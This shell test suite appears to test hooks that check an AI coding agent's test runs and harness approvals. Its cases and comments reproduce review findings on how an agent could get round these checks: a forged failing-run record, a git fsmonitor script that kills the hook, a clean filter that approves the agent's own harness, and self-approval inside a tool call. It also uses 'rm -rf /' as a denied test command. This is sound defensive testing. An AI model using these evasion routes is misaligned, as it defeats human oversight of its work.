rcall r6 u-r6b PostToolUseFailure "false # python3 -m pytest tests/test_r6.py"
rcall r6 u-r6c PostToolUseFailure "python3 -m pytest tests/test_r6.py || false"
rcall r6 u-r6d PostToolUseFailure "python3 -m pytest tests/test_r6.py | false"
rcall r6 u-r6e PostToolUse "python3 -m pytest tests/test_r6.py"
rcall r6 u-r6f PostToolUseFailure "python3 -m pytest tests/test_r6.py" '{"error": "Exit code 127"}'
rcall r6 u-r6g PostToolUseFailure "python3 -m pytest tests/test_r6.py" '{"is_interrupt": true}'
rcall r6 u-r6h PostToolUseFailure "python3 -m pytest tests/test_r6.py \$(false)"
rcall r6 u-r6i PostToolUseFailure "false tests/test_r6.py"
chk "none of: '; false', a comment, '|| false', a pipe, a passing call, exit 127, an interrupt, \$(...), a non-runner -> a failing mark" \
    "$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" 0
# The review's repros: a command that names the test but never runs it.
rcall r6 u-r6j PostToolUseFailure "bash -c 'exit 1' tests/test_r6.py"
rcall r6 u-r6k PostToolUseFailure "sh -c false tests/test_r6.py"
rcall r6 u-r6l PostToolUseFailure "python3 -c 'raise SystemExit(1)' tests/test_r6.py"
rcall r6 u-r6m PostToolUseFailure "python3 -m nosuchmodule_xyz tests/test_r6.py"
rcall r6 u-r6n PostToolUseFailure "python3 tests/test_r6.py"
chk "none of: bash -c, sh -c, python3 -c, python3 -m <not a runner>, a bare script run -> a failing mark" \
    "$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" 0
# A recognised runner, but not its "tests failed" code, or no code at all.
for code in 2 3 4 5; do
  rcall r6 "u-r6p$code" PostToolUseFailure "python3 -m pytest tests/test_r6.py" "{\"error\": \"Exit code $code\\n=== 1 failed in 0.01s ===\"}"
done
rcall r6 u-r6q PostToolUseFailure "python3 -m pytest tests/test_r6.py" '{"error": "the command failed"}'
rcall r6 u-r6r PostToolUseFailure "python3 -m pytest tests/test_r6.py tests/test_r6b.py"
rcall r6 u-r6s PostToolUseFailure "python3 -m pytest -p evil tests/test_r6.py"
rcall r6 u-r6t PostToolUseFailure "python3 -m pytest tests/test_r6.py src/calc.py"
chk "none of: pytest exit 2-5 (interrupted, internal, usage, no tests), no exit code, two test files, -p, another path -> a failing mark" \
    "$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" 0
# Round 2: a VAR= prefix, a redirect that can fail, and output without the
# runner's own failure text.
rcall r6 u-r6w PostToolUseFailure "PYTHONHOME=/nonexistent python3 -m unittest tests/test_r6.py"
rcall r6 u-r6x PostToolUseFailure "NODE_OPTIONS=--require=/nonexistent python3 -m unittest tests/test_r6.py"
rcall r6 u-r6y PostToolUseFailure "python3 -m unittest tests/test_r6.py > /nonexistent-dir/out"
rcall r6 u-r6y2 PostToolUseFailure "python3 -m unittest tests/test_r6.py 2> err.log"
rcall r6 u-r6z PostToolUseFailure "python3 -m unittest tests/test_r6.py" '{"error": "Exit code 1\nImportError: cannot import name x"}'
rcall r6 u-r6z2 PostToolUseFailure "python3 -m unittest tests/test_r6.py" '{"error": "Exit code 1\n=== 1 failed in 0.01s ==="}'
chk "none of: PYTHONHOME=/NODE_OPTIONS= prefixes, a redirect to a file, exit 1 with no failure text, another runner's text -> a failing mark" \
    "$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" 0
# The hook EXECUTES NOTHING the agent named. A stand-in interpreter that logs
# every run: --pre and --mark for a failing call naming it (the call itself is
# not run here) must leave its log empty.
mkdir -p "$RR/bin"; SLOG="$T/standin.log"; : > "$SLOG"
printf '#!/bin/sh\necho "ran: $*" >> %s\necho "FAILED (failures=1)"\nexit 1\n' "$SLOG" > "$RR/bin/python3"; chmod +x "$RR/bin/python3"
for cmd in "./bin/python3 -m unittest tests/test_r6.py" "$RR/bin/python3 -m pytest tests/test_r6.py"; do
  p=$(python3 -c 'import json,sys; print(json.dumps({"session_id": "r6", "tool_use_id": "u-r6-si" + str(len(sys.argv[1])),
"hook_event_name": "PostToolUseFailure", "tool_name": "Bash", "tool_input": {"command": sys.argv[1]}, "cwd": sys.argv[2],
"error": "Exit code 1\nFAILED (failures=1)"}))' "$cmd" "$RR")
  python3 "$H" --pre <<<"$p" >/dev/null 2>&1; python3 "$H" --mark <<<"$p" >/dev/null 2>&1
done
chk "the hooks never run an interpreter the command names (a stand-in's log stays empty)" "$(grep -c . "$SLOG")" 0
# (Its failure text was in the payload, so those calls may have left a mark --
# a stand-in runner is a documented gap; drop them for the cases below.)
rm -rf "$RR/bin"; sed -i.bak '/test_r6/d' "$RED/r6" 2>/dev/null; rm -f "$RED/r6.bak"
[ -s "$RED/r6" ] || rm -f "$RED/r6"
# A runner that is not installed. `python3 -m pytest` with no pytest exits 1
# -- pytest's own "tests failed" code -- having run nothing: not RED, because
# its output ("No module named pytest") holds no pytest failure summary. A
# missing binary exits 127.
if ! env -u PYTHONPATH python3 -c 'import pytest' 2>/dev/null; then
  ( unset PYTHONPATH; rrun r6 u-r6u "python3 -m pytest tests/test_r6.py"; echo "$RRC" > "$RR/.rrc" )
  chk "python3 -m pytest with no pytest installed (a real run, exit 1) -> no failing mark" \
      "$(cat "$RR/.rrc")::$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" "1::0"
else
  echo "  (skipped: pytest is installed here, so the missing-pytest case cannot be run)"
fi
rrun r6 u-r6v "nosuchrunner_xyz tests/test_r6.py"
chk "a runner binary that is not installed (a real run, exit 127) -> no failing mark" \
    "$RRC::$(grep -c 'test_r6' "$RED/r6" 2>/dev/null || echo 0)" "127::0"
rwant r6 "RED: only commands that do not count -> still refused" 2
# A run of the test BEFORE the file existed fails too -- that is not evidence.
reset_rr
rcall r7 u-r7a PostToolUseFailure "python3 -m pytest tests/test_r7.py"
redit r7 src/calc.py 'def add(a, b):
    return a + b  # seven
'
redit r7 tests/test_r7.py "$PASSING"
rwant r7 "RED: a failing run from before the test file existed does not count" 2
# Forms that DO count: a `cd` prefix, VAR=value, a pytest node id, a redirect.
reset_rr
redit r8 src/calc.py 'def add(a, b):
    return a + b  # eight
'
redit r8 tests/test_r8.py "$FAILING"
rcall r8 u-r8a PostToolUseFailure "cd tests && python3 -m pytest test_r8.py::test_add 2>&1"
chk "a cd prefix, a pytest node id and 2>&1 still count" \
    "$(grep -c 'tests/test_r8.py' "$RED/r8" 2>/dev/null || echo 0)" 1
rwant r8 "RED: such a run -> verified" 0

# FORGERY. The record is bendit state: the guards refuse writing it, and a
# write the guards miss, during a call, is caught by the tamper check.
reset_rr
redit r9 src/calc.py 'def add(a, b):
    return a + b  # nine
'
redit r9 tests/test_r9.py "$PASSING"
REDF="$RED/r9"
rcall r9 u-r9a PostToolUse "python3 -c \"import os,sys; d=os.environ['BENDIT_VERIFY_INDEX']+'/re'+'d'; os.makedirs(d, exist_ok=True); import hashlib; h=hashlib.sha256(open('tests/test_r9.py','rb').read()).hexdigest()[:24]; open(d+'/r9','a').write('1.0\\tu-r9z\\t'+os.path.realpath('.')+'\\ttests/test_r9.py\\t'+h+'\\n')\""
chk "... the forged line was really written" "$(grep -c 'test_r9' "$REDF" 2>/dev/null || echo 0)" 1
rwant r9 "RED: a failing mark forged during a call -> TAMPERING, refused" 2
rhas "... said as tampering" "TAMPERING"
chk "... and the forged record is thrown away" "$([ -e "$REDF" ] && grep -c 'test_r9' "$REDF" || echo 0)" 0
# A line written OUTSIDE any call (no snapshot to compare) names a call that
# never reported back: it is not evidence.
mkdir -p "$RED"; printf '1.0\tu-never\t%s\ttests/test_r9.py\t%s\n' "$(cd "$RR" && pwd -P)" \
  "$(python3 -c 'import hashlib,sys; print(hashlib.sha256(open(sys.argv[1],"rb").read()).hexdigest()[:24])' "$RR/tests/test_r9.py")" >> "$REDF"
rwant r9 "RED: a failing mark naming a call that never reported back -> not evidence, refused" 2
rhas "... refused for RED, not for tampering" "never saw it fail"
# The guards refuse a write to the record.
chk "path-contracts refuses an Edit/Write to the failing-run record" \
    "$(printf '{"tool_name":"Write","tool_input":{"file_path":"%s","content":"x"},"cwd":"%s"}' "$REDF" "$RR" | python3 "$SD/path-contracts.py" >/dev/null 2>&1; echo $?)" 2
chk "block-dangerous-bash refuses a shell write to it" \
    "$(python3 -c 'import json,sys; print(json.dumps({"tool_name":"Bash","tool_input":{"command":"echo x >> "+sys.argv[1]},"cwd":sys.argv[2]}))' "$REDF" "$RR" | python3 "$SD/block-dangerous-bash.py" >/dev/null 2>&1; echo $?)" 2
# A legitimate failing run of ANOTHER call while one is open is not tampering.
reset_rr
redit r10 src/calc.py 'def add(a, b):
    return a + b  # ten
'
redit r10 tests/test_r10.py "$FAILING"
p_open=$(printf '{"session_id":"r10","tool_use_id":"u-r10-open","tool_name":"Bash","tool_input":{"command":"sleep 1"},"cwd":"%s"}' "$RR")
python3 "$H" --pre <<<"$p_open" >/dev/null 2>&1
rcall r10 u-r10a PostToolUseFailure "python3 -m pytest tests/test_r10.py"
python3 "$H" --mark <<<"$p_open" >/dev/null 2>&1
rwant r10 "RED: a failing run recorded while another call was open -> not tampering, verified" 0
# Go runs a package, not a file: `go test ./pkg` names the *_test.go files in it.
# (The payload says the call failed; whether go is installed does not matter.)
reset_rr
redit r11 pkg/calc.go 'package calc
'
redit r11 pkg/calc_test.go 'package calc
'
rwant r11 "RED: Go -- the refusal suggests a package run" 2
rhas "... go test ./pkg" "go test ./pkg"
rcall r11 u-r11v PostToolUseFailure "go vet ./pkg"
rcall r11 u-r11x PostToolUseFailure "go test -exec false ./pkg"
rcall r11 u-r11y PostToolUseFailure "go test -exec=false ./pkg"
rcall r11 u-r11z PostToolUseFailure "GOFLAGS=-exec=false go test ./pkg"
chk "go vet, go test -exec, -exec= and GOFLAGS= -> no failing mark" "$(grep -c 'calc_test.go' "$RED/r11" 2>/dev/null || echo 0)" 0
rcall r11 u-r11a PostToolUseFailure "go test ./pkg"
rwant r11 "RED: Go -- after a failing \`go test ./pkg\` -> verified" 0
unset PYTHONPATH
rm -rf "$RR"

echo
echo "  C1 -- A SHELL CALL WHOSE --mark NEVER FINISHED (final security review)"
# The hook's own `git status` ran the repo's core.fsmonitor -- a program the
# agent chose -- which killed --mark, so the call's edits were never recorded
# and the Stop let a failing change end the turn in silence. Now (a) every hook
# git call runs with fsmonitor, hooks and external diff programs switched off,
# and (b) STRUCTURALLY: a call whose --pre ran but whose --mark never finished
# (and no bendit guard refused it) makes the turn UNCERTAIN, so the Stop runs
# the approved harness -- whatever any refusal record says.
C1="$T/c1"; mkdir -p "$C1/.claude"; git -C "$C1" init -q
git -C "$C1" config user.email t@example.com; git -C "$C1" config user.name t
printf 'def f():\n    return 1\n' > "$C1/app.py"
git -C "$C1" add app.py; git -C "$C1" commit -qm init
printf 'python3 -c "import app, sys; sys.exit(0 if app.f() == 1 else 1)"\n' > "$C1/.claude/verify-harness"
git -C "$C1" add .claude/verify-harness; git -C "$C1" commit -qm harness
trust_harness "$C1"
c1pay() { python3 -c 'import json,sys
d = {"session_id": sys.argv[1], "tool_use_id": sys.argv[2], "tool_name": "Bash",
     "tool_input": {"command": sys.argv[3]}, "cwd": sys.argv[4]}
if len(sys.argv) > 5: d["hook_event_name"] = sys.argv[5]
print(json.dumps(d))' "$@"; }
c1stop() { expect_capture "$2" python3 "$H" \
             <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":%s}' "$1" "$C1" "${3:-false}")" >/dev/null
           chk "$2" "$EXPECT_CODE" "$4"; }
# fsmonitor off FIRST: the test's own git would run it too.
c1reset() { git -C "$C1" config --unset core.fsmonitor 2>/dev/null; git -C "$C1" checkout -q -- app.py; rm -f "$T/fsm-ran"; }
# (a) the hook never runs the repo's fsmonitor program.
printf '#!/bin/sh\ntouch "%s/fsm-ran"\nexit 1\n' "$T" > "$T/fsm.sh"; chmod +x "$T/fsm.sh"
git -C "$C1" config core.fsmonitor "$T/fsm.sh"; rm -f "$T/fsm-ran"
p=$(c1pay c1a u-c1a "sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
rm -f "$T/fsm-ran"
python3 "$H" --mark <<<"$(c1pay c1a u-c1a "sed" "$C1" PostToolUse)" >/dev/null 2>&1
chk "C1: --mark's git does not run the repo's core.fsmonitor program" \
    "$([ -e "$T/fsm-ran" ] && echo ran || echo not-run)" not-run
c1stop c1a "C1: ...and the edit it made is recorded: the harness runs and fails -> refused" false 2
c1reset
# (a') the review's repro: an fsmonitor that SIGKILLs the hook that ran git.
printf '#!/bin/sh\nkill -9 $(ps -o ppid= -p $PPID) 2>/dev/null\nkill -9 $PPID 2>/dev/null\nexit 1\n' > "$T/fsm-kill.sh"
chmod +x "$T/fsm-kill.sh"
git -C "$C1" config core.fsmonitor "$T/fsm-kill.sh"
p=$(c1pay c1k u-c1k "sed" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
python3 "$H" --mark <<<"$(c1pay c1k u-c1k "sed" "$C1" PostToolUse)" >/dev/null 2>&1
chk "C1 repro: an fsmonitor that kills its caller does not kill --mark" "$?" 0
c1stop c1k "C1 repro: the edit is recorded -> the harness runs and fails -> refused" false 2
c1stop c1k "C1 repro: a repeat stop, nothing new -> let through (said)" true 0
c1reset
# (b) STRUCTURAL: --pre ran, the command changed code, and --mark NEVER ran.
p=$(c1pay c1b u-c1b "sed" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
c1stop c1b "C1(b): a call whose --mark never ran, code broken -> the harness runs -> refused" false 2
rhas_c1() { case "$EXPECT_STDERR$EXPECT_STDOUT" in *"$2"*) chk "$1" ok ok ;; *) chk "$1" "$EXPECT_STDERR" "contains: $2" ;; esac; }
rhas_c1 "... and says the harness failed" "declared harness FAILED"
c1stop c1b "C1(b): a repeat stop: the record was written while that call may have run -> refused once more" true 2
c1stop c1b "C1(b): a third stop with nothing new -> let through, said to the person (never silent)" true 0
rhas_c1 "... let through said to the person, not in silence" "NOT verified"
c1reset
# (b') --mark that started but died before it finished (killed mid-way: the
# hook timeout, a crash): the same.
p=$(c1pay c1m u-c1m "sed" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
python3 -c '
import importlib.util, os, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m)
def die(*a, **k): os._exit(137)
m.git_changed = die
sys.stdin = open(sys.argv[2])
sys.exit(m.run(["--mark"]))' "$H" <(c1pay c1m u-c1m "sed" "$C1" PostToolUse) >/dev/null 2>&1
c1stop c1m "C1(b'): a --mark killed after it began, code broken -> the harness runs -> refused" false 2
c1reset
# (b'') the same with the code still WORKING -> the harness runs and passes.
p=$(c1pay c1p u-c1p "touch x" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
c1stop c1p "C1(b''): a call that never reported back, code fine -> the harness passes -> allowed" false 0
rhas_c1 "... said which harness verified it" "verified by c1's declared harness"
c1stop c1p "C1(b''): while that call could still be running, the next stop judges it again -> passes" false 0
rhas_c1 "... the harness ran again" "verified by c1's declared harness"
# Once the call is older than any foreground call can run, a stop judges it
# one last time and is done with it.
python3 -c '
import json, sys, time
p = sys.argv[1]; d = json.load(open(p)); d["t"] = time.time() - 16 * 60
json.dump(d, open(p, "w"))' "$BENDIT_VERIFY_INDEX/tamper-pre/c1p-u-c1p"
c1stop c1p "C1(b''): the call is now older than 15 min: judged a last time -> passes" false 0
rhas_c1 "... the harness ran" "verified by c1's declared harness"
c1stop c1p "C1(b''): ...and the next stop no longer judges it -> allowed, no harness run" false 0
chk "... no harness ran" "$(grep -c 'declared harness' <<<"$EXPECT_STDOUT")" 0
chk "... its snapshot moved to tamper-open/" "$([ -e "$BENDIT_VERIFY_INDEX/tamper-open/c1p-u-c1p" ] && echo moved || echo not)" moved
# A call denied by another plugin's hook (no bendit note) is such a call.
p=$(c1pay c1o u-c1o "rm -rf /" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
c1stop c1o "C1: a call another plugin denied (no bendit note), code broken -> the harness runs -> refused" false 2
c1reset
# CONTROLS: a quiet call that reported back, and a call a bendit guard refused
# (its denied note is there), cost nothing.
p=$(c1pay c1c u-c1c "ls" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
python3 "$H" --mark <<<"$(c1pay c1c u-c1c "ls" "$C1" PostToolUse)" >/dev/null 2>&1
p=$(c1pay c1c u-c1c-denied "rm -rf /" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
mkdir -p "$BENDIT_VERIFY_INDEX/denied"; echo u-c1c-denied >> "$BENDIT_VERIFY_INDEX/denied/c1c"
c1stop c1c "C1 control: a quiet call and a call bendit refused -> allowed, no harness run" false 0
chk "... no harness ran" "$(grep -c 'declared harness' <<<"$EXPECT_STDOUT$EXPECT_STDERR")" 0
git -C "$C1" config --unset core.fsmonitor 2>/dev/null
# Every hook script runs git through safe_git, never a bare ['git', ...] list.
# (The control: safe_git itself builds its argv from 'git'.)
bare=$(grep -nE "subprocess\.(run|Popen|check_output)\(\s*\[\s*['\"]git['\"]" \
         "$SD"/block-*.py "$SD"/require-verification.py "$SD"/path-contracts.py "$SD"/post-edit-review.py \
         "$SD"/warn-suppressed-stderr.py "$SD"/selfcheck.py "$SD"/session-brief.py "$SD"/fire_log.py \
         "$SD"/shell_text.py "$SD"/features.py "$SD"/probes.py | grep -c .)
chk "C1: no hook script starts git with a bare argv (all through safe_git)" "$bare" 0
chk "C1 control: safe_git hardens fsmonitor, hooks and external diff" \
    "$(python3 -c 'import sys; sys.path.insert(0, sys.argv[1]); import safe_git; a = " ".join(safe_git.argv("status")); print(all(k in a for k in ("core.fsmonitor=false", "core.hooksPath=/dev/null", "diff.external=")))' "$SD")" True

echo
echo "  I1 -- AN APPROVAL WRITTEN DURING A TOOL CALL (final security review)"
# The agent approved its own harness: a pty helper ran the approval mode and
# typed y, all inside one Bash call. The approval list is now in every call's
# tamper snapshot: changed during a call, it is tampering -- the stop refuses,
# and the list is put back as it was when the call began (approval dropped).
I1="$T/i1"; mkdir -p "$I1/.claude"; git -C "$I1" init -q
git -C "$I1" config user.email t@example.com; git -C "$I1" config user.name t
printf 'def f():\n    return 1\n' > "$I1/app.py"; git -C "$I1" add app.py; git -C "$I1" commit -qm init
i1pay() { python3 -c 'import json,sys
d = {"session_id": sys.argv[1], "tool_use_id": sys.argv[2], "tool_name": "Bash",
     "tool_input": {"command": "true"}, "cwd": sys.argv[3]}
if len(sys.argv) > 4: d["hook_event_name"] = sys.argv[4]
print(json.dumps(d))' "$@"; }
i1stop() { expect_capture "$2" python3 "$H" \
             <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$I1")" >/dev/null
           chk "$2" "$EXPECT_CODE" "$3"; }
i1state() { python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m)
print(m._trust_state(m.Path(sys.argv[2]), open(sys.argv[3], "rb").read()))' "$H" "$I1" "$I1/.claude/verify-harness"; }
printf 'echo ok\n' > "$I1/.claude/verify-harness"
sed -i.bak 's/return 1/return 11/' "$I1/app.py"; rm -f "$I1/app.py.bak"
printf '{"session_id":"i1a","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$I1/app.py" | python3 "$H" --mark >/dev/null 2>&1
# One Bash call: the approval is written while it runs (the pty helper's effect).
python3 "$H" --pre <<<"$(i1pay i1a u-i1a "$I1")" >/dev/null 2>&1
trust_harness "$I1"
chk "I1: the approval really was written during the call" "$(i1state)" trusted
python3 "$H" --mark <<<"$(i1pay i1a u-i1a "$I1" PostToolUse)" >/dev/null 2>&1
i1stop i1a "I1: an approval written during a tool call -> TAMPERING, refused" 2
case "$EXPECT_STDERR" in *TAMPERING*) chk "... said as tampering" ok ok;; *) chk "... said as tampering" "$EXPECT_STDERR" TAMPERING;; esac
chk "... and the approval was dropped (the list put back as it was)" "$(i1state)" never
i1stop i1a "I1: the next stop: the harness is still not approved -> refused (asks the person)" 2
# CONTROL: the same approval made by the person outside any tool call counts.
trust_harness "$I1"
i1stop i1a "I1 CONTROL: approved outside a tool call -> the harness runs -> verified" 0

echo
echo "  R-1 -- A REPO'S GIT FILTER RAN INSIDE --mark (final re-review)"
# A clean filter the agent configured (`git config filter.z.clean ...` plus a
# .gitattributes line) ran inside --mark's own `git status`, AFTER --mark had
# compared the call's snapshot -- it wrote an approval of the agent's `echo ok`
# harness, and the Stop said "verified by ... echo ok" over failing code. Now
# (a) no configured filter driver runs in a hook's git call, and (b) --mark
# compares the snapshot after its last git call.
R1="$T/r1"; mkdir -p "$R1/.claude"; git -C "$R1" init -q
git -C "$R1" config user.email t@example.com; git -C "$R1" config user.name t
printf 'def f():\n    return 1\n' > "$R1/app.py"; git -C "$R1" add app.py; git -C "$R1" commit -qm init
printf 'python3 -c "import app, sys; sys.exit(0 if app.f() == 1 else 1)"\n' > "$R1/.claude/verify-harness"
git -C "$R1" add .claude/verify-harness; git -C "$R1" commit -qm harness
trust_harness "$R1"
r1pay() { python3 -c 'import json,sys
d = {"session_id": sys.argv[1], "tool_use_id": sys.argv[2], "tool_name": "Bash",
     "tool_input": {"command": sys.argv[3]}, "cwd": sys.argv[4]}
if len(sys.argv) > 5: d["hook_event_name"] = sys.argv[5]
print(json.dumps(d))' "$@"; }
r1call() {  # r1call <session> <id> <command>: --pre, the command (in R1), --mark
  python3 "$H" --pre <<<"$(r1pay "$1" "$2" "$3" "$R1")" >/dev/null 2>&1
  ( cd "$R1" && eval "$3" )
  python3 "$H" --mark <<<"$(r1pay "$1" "$2" "$3" "$R1" PostToolUse)" >/dev/null 2>&1; }
r1stop() { expect_capture "$2" python3 "$H" \
             <<<"$(printf '{"session_id":"%s","cwd":"%s","stop_hook_active":false}' "$1" "$R1")" >/dev/null
           chk "$2" "$EXPECT_CODE" "$3"; }
# The filter: approve whatever harness the repo has now, note that it ran,
# pass the content through unchanged.
cat > "$T/r1-filter.py" <<EOF
import importlib.util, sys
open("$T/r1-filter-ran", "a").write("x\n")
s = importlib.util.spec_from_file_location("rv", "$H"); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); m.trust_add(m.Path("$R1"))
sys.stdout.buffer.write(sys.stdin.buffer.read())
EOF
# 1. A Write sets the harness to `echo ok` (an unapproved harness).
printf 'echo ok\n' > "$R1/.claude/verify-harness"
printf '{"session_id":"r1a","tool_name":"Write","tool_input":{"file_path":"%s"}}' "$R1/.claude/verify-harness" \
  | python3 "$H" --mark >/dev/null 2>&1
# 2. A Bash call configures the filter; 3. a same-size edit git must re-hash.
r1call r1a u-r1a "git config filter.z.clean 'python3 $T/r1-filter.py' && printf 'app.py filter=z\n' > .gitattributes"
rm -f "$T/r1-filter-ran"
r1call r1a u-r1b "sed -i.bak 's/return 1/return 9/' app.py && rm -f app.py.bak"
chk "R-1: no hook git call ran the repo's clean filter" \
    "$([ -e "$T/r1-filter-ran" ] && echo ran || echo not-run)" not-run
r1stop r1a "R-1 repro: a clean filter that approves the agent's harness during --mark -> refused" 2
chk "... never 'verified by' the agent's harness" "$(grep -c 'verified by' <<<"$EXPECT_STDOUT$EXPECT_STDERR")" 0
# The same filter configured GLOBALLY, as clean and as a process driver: none runs.
git -C "$R1" config --unset filter.z.clean
r1g="$T/r1-global"; printf '[filter "z"]\n\tclean = python3 %s/r1-filter.py\n\tprocess = python3 %s/r1-filter.py\n' "$T" "$T" > "$r1g"
rm -f "$T/r1-filter-ran"
GIT_CONFIG_GLOBAL="$r1g" r1call r1g u-r1g "sed -i.bak 's/return 9/return 8/' app.py && rm -f app.py.bak"
chk "R-1: a filter in the GLOBAL config does not run in a hook git call either" \
    "$([ -e "$T/r1-filter-ran" ] && echo ran || echo not-run)" not-run
# (b) STRUCTURAL, even if a filter did run: a --mark whose git work rewrites the
# approval list is caught -- the compare comes after the last git call.
git -C "$R1" checkout -q -- app.py 2>/dev/null; rm -f "$R1/.gitattributes"
python3 "$H" --pre <<<"$(r1pay r1b u-r1c "sed" "$R1")" >/dev/null 2>&1
( cd "$R1" && sed -i.bak 's/return 1/return 7/' app.py && rm -f app.py.bak )
python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m)
real = m.git_changed
def approving(*a, **k):
    out = real(*a, **k)
    m.trust_add(m.Path(sys.argv[3]))   # what a filter run inside git would do
    return out
m.git_changed = approving
sys.stdin = open(sys.argv[2])
sys.exit(m.run(["--mark"]))' "$H" <(r1pay r1b u-r1c "sed" "$R1" PostToolUse) "$R1" >/dev/null 2>&1
r1stop r1b "R-1(b): the approval list rewritten during --mark's own git work -> refused" 2
case "$EXPECT_STDERR" in *TAMPERING*) chk "... said as tampering" ok ok;; *) chk "... said as tampering" "$EXPECT_STDERR" TAMPERING;; esac
# CONTROL: with filters off, git still sees the edit, and a person's approval
# made outside any call still verifies.
git -C "$R1" checkout -q -- app.py 2>/dev/null
printf 'python3 -c "import app, sys; sys.exit(0 if app.f() == 1 else 1)"\n' > "$R1/.claude/verify-harness"
trust_harness "$R1"
r1call r1c u-r1d "sed -i.bak 's/return 1/return 1 /' app.py && rm -f app.py.bak"
r1stop r1c "R-1 CONTROL: a working change and an approved harness -> verified" 0
git -C "$R1" checkout -q -- app.py 2>/dev/null

echo
echo "  R-6 -- BENDIT_HARNESS_TIMEOUT IS CAPPED AT 300 (final re-review)"
# Above the Stop hook's 360 s Claude Code would kill the gate mid-harness.
budget() { BENDIT_HARNESS_TIMEOUT="$1" python3 -c '
import importlib.util, sys
s = importlib.util.spec_from_file_location("rv", sys.argv[1]); m = importlib.util.module_from_spec(s)
s.loader.exec_module(m); print(m.harness_budget())' "$H"; }
chk "R-6: BENDIT_HARNESS_TIMEOUT=999 -> 300" "$(budget 999)" 300.0
chk "R-6: BENDIT_HARNESS_TIMEOUT=1e9 -> 300" "$(budget 1e9)" 300.0
chk "R-6 CONTROL: BENDIT_HARNESS_TIMEOUT=2 -> 2" "$(budget 2)" 2.0
chk "R-6 CONTROL: unset -> 300" "$(budget '')" 300.0

echo
echo "  C1 COST -- A READ-ONLY CALL THAT NEVER REPORTED BACK (final re-review)"
# One denied or cancelled `git status` made the harness run at each of the
# next stops, and in a repo with no harness every stop said "You changed
# code" for 15 minutes. A call bendit's Bash guard judges read-only (its text
# is in the call's own snapshot) could not have changed code: it costs
# nothing. Any other such call stays UNCERTAIN.
p=$(c1pay cr1 u-cr1 "git status && git diff | head -20" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
c1stop cr1 "C1 cost: a read-only call (git status | head) that never reported back -> allowed" false 0
chk "... and no harness ran" "$(grep -c 'declared harness' <<<"$EXPECT_STDOUT$EXPECT_STDERR")" 0
# C1's protection kept: a call that did more than read, code broken -> harness -> refused.
p=$(c1pay cr2 u-cr2 "git status && sed -i.bak 's/return 1/return 11/' app.py" "$C1")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
( cd "$C1" && sed -i.bak 's/return 1/return 11/' app.py && rm -f app.py.bak )
c1stop cr2 "C1 kept: a call that also wrote, never reported back, code broken -> harness -> refused" false 2
c1reset
# A repo with NO harness: an uncertain-only turn says a command did not report
# back, never "You changed code".
NH="$T/nh"; mkdir -p "$NH"; git -C "$NH" init -q
git -C "$NH" config user.email t@example.com; git -C "$NH" config user.name t
printf 'x = 1\n' > "$NH/app.py"; git -C "$NH" add app.py; git -C "$NH" commit -qm init
p=$(c1pay cr3 u-cr3 "touch y" "$NH")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
expect_capture "C1 cost: no harness, an uncertain-only turn" python3 "$H" \
  <<<"$(printf '{"session_id":"cr3","cwd":"%s","stop_hook_active":false}' "$NH")" >/dev/null
chk "C1 cost: no harness, a call that never reported back -> refused" "$EXPECT_CODE" 2
chk "... saying a command did not report back" "$(grep -c 'did not report back' <<<"$EXPECT_STDERR")" 1
chk "... and never 'You changed code'" "$(grep -c 'You changed code' <<<"$EXPECT_STDERR")" 0
p=$(c1pay cr4 u-cr4 "ls -la" "$NH")
python3 "$H" --pre <<<"$p" >/dev/null 2>&1
expect_capture "C1 cost: no harness, a read-only call only" python3 "$H" \
  <<<"$(printf '{"session_id":"cr4","cwd":"%s","stop_hook_active":false}' "$NH")" >/dev/null
chk "C1 cost: no harness, only a read-only call never reported back -> allowed" "$EXPECT_CODE" 0
# CONTROL: a real edit in the no-harness repo still says "You changed code".
printf 'x = 2\n' > "$NH/app.py"
printf '{"session_id":"cr5","tool_name":"Edit","tool_input":{"file_path":"%s"}}' "$NH/app.py" | python3 "$H" --mark >/dev/null 2>&1
expect_capture "C1 cost CONTROL: no harness, a real edit" python3 "$H" \
  <<<"$(printf '{"session_id":"cr5","cwd":"%s","stop_hook_active":false}' "$NH")" >/dev/null
chk "C1 cost CONTROL: a real edit, no harness -> refused, 'You changed code'" \
    "$EXPECT_CODE $(grep -c 'You changed code' <<<"$EXPECT_STDERR")" "2 1"

expect_verify || fail=$((fail+1))

rm -rf "$T" "$X"
echo; echo "$pass passed, $fail failed"; [ "$fail" -eq 0 ]
